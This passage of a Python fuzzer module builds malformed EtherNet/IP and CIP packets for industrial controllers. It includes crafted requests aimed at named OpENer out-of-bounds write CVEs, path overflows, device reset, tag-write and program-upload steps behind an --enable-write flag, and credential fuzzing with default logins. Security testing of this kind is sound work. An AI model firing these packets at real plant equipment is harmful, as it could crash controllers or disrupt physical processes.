                                Byte("Link_Address", 0x00, fuzzable=False),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # Connection Manager request carrying an oversized, looping EPATH that
        # ends mid logical segment (a trailing lone 0x20 opener with no class
        # byte). A length-driven path parser that walks segment-by-segment reads
        # past the end of the buffer. See ref/ethernetip/cve_patterns.json.
        conn_mgr_path_overflow = Request(
            "EIP_ConnMgr_Path_Overflow",
            children=(
                Block(
                    "EIP_Encap_Header_ConnMgrOvf",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_ConnMgr_PathOvf_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_ConnMgr_PathOvf_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request_ConnMgrOvf",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                    fuzzable=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request_ConnMgrOvf",
                            children=(
                                Byte("Service", 0x54, fuzzable=False),  # Forward_Open
                                # Declared path size far exceeds the real EPATH.
                                Group(
                                    "Path_Size_Overflow",
                                    values=[
                                        b"\x40",  # 64 words = 128 bytes
                                        b"\x7f",  # 127 words = 254 bytes
                                        b"\x80",  # 128 words (sign bit)
                                        b"\xff",  # 255 words = 510 bytes (maximum)
                                    ],
                                ),
                                # Looping EPATH to Connection Manager (class 0x06),
                                # padded, ending mid-segment with a lone 0x20 opener.
                                SmartString(
                                    "Path_Data",
                                    ("\x20\x06\x24\x01" * 64) + "\x20",
                                    max_len=512,
                                ),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # CIP Get/Set_Attribute_List with a lying attribute_count.
        # CVE-2022-43604 (Get_Attribute_List, service 0x03) and
        # CVE-2022-43605 (Set_Attribute_List, service 0x04): OpENer OOB
        # write (CWE-787, CVSS 9.8). The request's attribute_count field
        # claims more attribute entries than the body actually carries; a
        # parser that trusts the count walks past the end of the received
        # buffer. attribute_count is the fuzzable field (a Group of
        # little-endian Word values), and only a single attribute entry is
        # present below, so any declared count above 1 is an OOB read/write.
        # 0xFFFF pairs a maximal count with the short 1-entry list; the
        # smaller values give the boundary desync cases (0/1/2/8/256/0x7FFF).
        # ================================================================

        # Shared attribute_count values (little-endian Word). Every value
        # except 0x0001 declares more entries than the single entry present
        # in the body, so the count over-runs the buffer.
        _attr_count_oob_values = [
            b"\xff\xff",  # 0xFFFF declared vs 1 present (maximal OOB)
            b"\xff\x7f",  # 0x7FFF declared vs 1 present
            b"\x00\x01",  # 0x0100 = 256 declared vs 1 present
            b"\x08\x00",  # 8 declared vs 1 present
            b"\x02\x00",  # 2 declared vs 1 present (smallest desync)
            b"\x01\x00",  # 1 declared vs 1 present (valid baseline)
            b"\x00\x00",  # 0 declared (boundary)
        ]

        # CVE-2022-43604: Get_Attribute_List (service 0x03), attribute_count
        # exceeds the single attribute-id entry present.
        get_attribute_list_oob = Request(
            "EIP_Get_Attribute_List_OOB",
            children=(
                Block(
                    "EIP_Encap_Header_GET_ATTR_LIST",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_Get_Attr_List_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_Get_Attr_List_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request_GetAttrList",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                    fuzzable=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request_GetAttrList",
                            children=(
                                Byte("Service", 0x03, fuzzable=False),  # Get_Attribute_List
                                Byte("Request_Path_Size", 0x02, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                Byte("Class_ID", 0x01, fuzzable=False),  # Identity object
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01, fuzzable=False),
                                # attribute_count lies about how many attribute
                                # IDs follow (CVE-2022-43604).
                                Group("Attribute_Count", values=_attr_count_oob_values),
                                # Only ONE attribute-id entry is actually present.
                                Word("Attribute_ID_1", 0x0001, endian="<", fuzzable=False),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CVE-2022-43605: Set_Attribute_List (service 0x04), attribute_count
        # exceeds the single attribute-id/data entry present.
        set_attribute_list_oob = Request(
            "EIP_Set_Attribute_List_OOB",
            children=(
                Block(
                    "EIP_Encap_Header_SET_ATTR_LIST",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_Set_Attr_List_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_Set_Attr_List_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request_SetAttrList",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                    fuzzable=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request_SetAttrList",
                            children=(
                                Byte("Service", 0x04, fuzzable=False),  # Set_Attribute_List
                                Byte("Request_Path_Size", 0x02, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                Byte("Class_ID", 0x01, fuzzable=False),  # Identity object
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01, fuzzable=False),
                                # attribute_count lies about how many
                                # attribute-id/data entries follow (CVE-2022-43605).
                                Group("Attribute_Count", values=_attr_count_oob_values),
                                # Only ONE attribute entry (id + data) present.
                                Word("Attribute_ID_1", 0x0001, endian="<", fuzzable=False),
                                Word("Attribute_Data_1", 0x0000, endian="<", fuzzable=False),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # TCP/IP Interface Object (Class 0xF5)
        tcpip_get = Request(
            "EIP_TCPIP_Object",
            children=(
                Block(
                    "EIP_Encap_Header_TCPIP",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_TCPIP_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_TCPIP_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0008, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte(
                                    "Service", 0x0E, fuzzable=svc_fuzzable
                                ),  # Get Attribute Single
                                Byte("Path_Size", 0x03),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0xF5),  # TCP/IP Interface
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Attribute_ID is an EPATH segment (0x30 <id>), not request data
                                Byte("Attribute_Segment", 0x30, fuzzable=False),
                                Byte("Attribute_ID", 0x05),  # IP Address
                            ),
                        ),
                    ),
                ),
            ),
        )

        # Ethernet Link Object (Class 0xF6)
        ethlink_get = Request(
            "EIP_EthLink_Object",
            children=(
                Block(
                    "EIP_Encap_Header_ETHLINK",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_EthLink_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_EthLink_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0008, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x0E, fuzzable=svc_fuzzable),
                                Byte("Path_Size", 0x03),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0xF6),  # Ethernet Link
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Attribute_ID is an EPATH segment (0x30 <id>), not request data
                                Byte("Attribute_Segment", 0x30, fuzzable=False),
                                Byte("Attribute_ID", 0x03),  # MAC Address
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # CIP SECURITY AUTHENTICATION REQUESTS
        # Uses SmartString CREDENTIAL for credential fuzzing
        # ================================================================

        # Get credentials from options
        cip_username = self.config.get_option("cip_username", "") or "admin"
        cip_password = self.config.get_option("cip_password", "") or "password"

        # CIP Security Object (Class 0x5D) - Get Security Profiles
        cip_security_get = Request(
            "EIP_CIP_Security_Get",
            children=(
                Block(
                    "EIP_Encap_Header_SEC",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Security_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Security_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0006, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x01, fuzzable=svc_fuzzable),  # Get Attributes All
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x5D),  # CIP Security Object
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Security - User Authentication Request
        cip_user_auth = Request(
            "EIP_CIP_User_Auth",
            children=(
                Block(
                    "EIP_Encap_Header_AUTH",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Auth_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Auth_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte(
                                    "Service", 0x4B, fuzzable=svc_fuzzable
                                ),  # Begin_Session (CIP Security service)
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x5D),  # CIP Security Object
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Authentication data using SmartString CREDENTIAL
                                Size("Username_Length", block_name="CIP_Username", length=1),
                                SmartString(
                                    "CIP_Username",
                                    cip_username,
                                    max_len=32,
                                    context=StringContext.CREDENTIAL,
                                ),
                                Size("Password_Length", block_name="CIP_Password", length=1),
                                SmartString(
                                    "CIP_Password",
                                    cip_password,
                                    max_len=32,
                                    context=StringContext.CREDENTIAL,
                                ),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Security - Certificate-based Authentication
        cip_cert_auth = Request(
            "EIP_CIP_Cert_Auth",
            children=(
                Block(
                    "EIP_Encap_Header_CERT",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Cert_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Cert_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte(
                                    "Service", 0x4C, fuzzable=svc_fuzzable
                                ),  # Authenticate (CIP Security service)
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x5D),
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Certificate subject - use SmartString CREDENTIAL
                                Byte("Cert_Type", 0x01),  # X.509 certificate
                                Size(
                                    "Cert_Length", block_name="Cert_Subject", length=2, endian="<"
                                ),
                                SmartString(
                                    "Cert_Subject",
                                    cip_username,
                                    max_len=32,
                                    context=StringContext.CREDENTIAL,
                                ),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Security - Session Key Exchange
        cip_key_exchange = Request(
            "EIP_CIP_Key_Exchange",
            children=(
                Block(
                    "EIP_Encap_Header_KEY",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Key_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Key_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte(
                                    "Service", 0x4D, fuzzable=svc_fuzzable
                                ),  # Key_Exchange (CIP Security service)
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x5D),
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Session key data - use SmartString CREDENTIAL for key material
                                DWord("Session_ID", 0x12345678, endian="<"),
                                SmartString(
                                    "Session_Key",
                                    cip_password,
                                    max_len=32,
                                    context=StringContext.CREDENTIAL,
                                ),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Security - Malformed Authentication (boundary testing)
        cip_auth_malformed = Request(
            "EIP_CIP_Auth_Malformed",
            children=(
                Block(
                    "EIP_Encap_Header_MAL",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Auth_Mal_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Auth_Mal_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x4B, fuzzable=svc_fuzzable),  # Begin_Session
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x5D),
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Malformed auth data
                                Group(
                                    "Malformed_Auth",
                                    values=[
                                        b"\xff" * 10,  # All 0xFF
                                        b"\x00" * 10,  # All 0x00
                                        b"\xff\x00" * 5,  # Alternating
                                        b"A" * 256,  # Oversized
                                    ],
                                ),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # OPTIMIZED REQUEST ORDERING
        # Requests are connected in phase order for maximum early coverage
        # Use --enable or --disable CLI flags to select specific groups
        # ================================================================

        # ==================== PHASE 1: QUICK COVERAGE (~30 sec) ====================
        if self.is_request_enabled("EIP_Baseline"):
            self.session.connect(quick_eip_coverage)  # All 10 EIP commands
            self.session.connect(quick_cip_coverage)  # CIP service sweep
            if not quick_cip_enable_write:
                self.log.warning(
                    "[EIP] Quick CIP sweep limited to read-only services "
                    "(enable destructive services with --enable-write)"
                )

        if self.is_request_enabled("CIP_Class_Enumeration"):
            self.session.connect(cip_class_enumeration)  # Well-known CIP object classes

        # ==================== PHASE 2: HIGH-CRASH TESTS (~3 min) ====================
        if self.is_request_enabled("EIP_Overflow"):
            self.session.connect(malformed)  # Buffer overflow (0xFFFF fields)
            self.session.connect(length_overflow)  # Length field overflow
            self.session.connect(command_overflow)  # Invalid commands with overflow
            self.session.connect(cip_path_overflow)  # CIP path length overflow

        if self.is_request_enabled("EIP_Header_Malformed"):
            self.session.connect(session_overflow)  # Session handle boundary

        # ============ PHASE 2b: CIP CONNECTION-MANAGEMENT MALFORMATION ============
        if self.is_request_enabled("EIP_ForwardClose_Malformed"):
            self.session.connect(forward_close_malformed)  # CVE-2025-7693
        # Forward_Open (0x54) opens a connection and Set_Attribute_List (0x04)
        # writes, so both stay behind --enable-write like the Phase-3 requests.
        gated_connmgmt_skipped = []
        if self.is_request_enabled("EIP_ForwardOpen_Malformed"):
            if quick_cip_enable_write:
                self.session.connect(forward_open_malformed)  # Oversized conn-path/params
            else:
                gated_connmgmt_skipped.append("EIP_ForwardOpen_Malformed")
        if self.is_request_enabled("EIP_ConnMgr_Path_Overflow"):
            if quick_cip_enable_write:
                self.session.connect(conn_mgr_path_overflow)  # Oversized/looping EPATH
            else:
                gated_connmgmt_skipped.append("EIP_ConnMgr_Path_Overflow")
        if self.is_request_enabled("EIP_Attribute_List_OOB"):
            # attribute_count > entries present -> OOB read/write
            self.session.connect(get_attribute_list_oob)  # CVE-2022-43604
            if quick_cip_enable_write:
                self.session.connect(set_attribute_list_oob)  # CVE-2022-43605
            else:
                gated_connmgmt_skipped.append("Set_Attribute_List (EIP_Attribute_List_OOB)")
        if gated_connmgmt_skipped:
            self.log.warning(
                f"[EIP] Skipped {', '.join(gated_connmgmt_skipped)} (enable with --enable-write)"
            )

        # ==================== PHASE 3: CVE-TARGETED WRITES (~3 min) ====================
        enable_write = self.config.get_option("enable_write", False)

        if self.is_request_enabled("EIP_Write_Operations") and enable_write:
            self.session.connect(set_attribute)  # CIP Set Attribute (config manip)
            self.session.connect(write_tag)  # CIP Write Tag (tag manip)
            self.session.connect(forward_open)  # Forward Open (connection manip)
            self.session.connect(reset_service)  # Reset service (device restart)
        elif self.is_request_enabled("EIP_Write_Operations") and not enable_write:
            self.log.warning("[EIP] Write operations skipped (enable with --enable-write)")

        if self.is_request_enabled("EIP_Program_Attack") and enable_write:
            self.session.connect(program_attack)  # Program upload/download
        elif self.is_request_enabled("EIP_Program_Attack") and not enable_write:
            self.log.warning("[EIP] Program attack skipped (enable with --enable-write)")

        # ==================== PHASE 4: BOUNDARY TESTS (~3 min) ====================
        if self.is_request_enabled("EIP_Boundary"):
            self.session.connect(cpf_boundary)  # CPF item count boundary
            self.session.connect(context_boundary)  # Context field boundary

        # ==================== PHASE 5: REMAINING TESTS ====================
        if self.is_request_enabled("EIP_Read_Operations"):
            self.session.connect(get_attribute)  # CIP Get Attribute Single
            self.session.connect(get_all)  # CIP Get Attribute All
            self.session.connect(read_tag)  # CIP Read Tag
            self.session.connect(multiple_service)  # Multiple Service Packet
            self.session.connect(forward_close)  # Forward Close

        if self.is_request_enabled("EIP_Session"):
            self.session.connect(list_services)  # List Services
            self.session.connect(list_identity)  # List Identity
            self.session.connect(register_session)  # Register Session
            self.session.connect(unregister_session)  # Unregister Session
            self.session.connect(nop)  # NOP

        if self.is_request_enabled("EIP_Network_Objects"):
            self.session.connect(tcpip_get)  # TCP/IP Interface Object
            self.session.connect(ethlink_get)  # Ethernet Link Object

        # ==================== CIP SECURITY AUTHENTICATION ====================
        if self.is_request_enabled("EIP_CIP_Security") and self.config.get_option(
            "enable_auth", False
        ):
            self.session.connect(cip_security_get)  # CIP Security Object attributes
            self.session.connect(cip_user_auth)  # User authentication
            self.session.connect(cip_cert_auth)  # Certificate authentication
            self.session.connect(cip_key_exchange)  # Session key exchange
            self.session.connect(cip_auth_malformed)  # Malformed auth (boundary test)


__all__ = ["EtherNetIPFuzzer"]
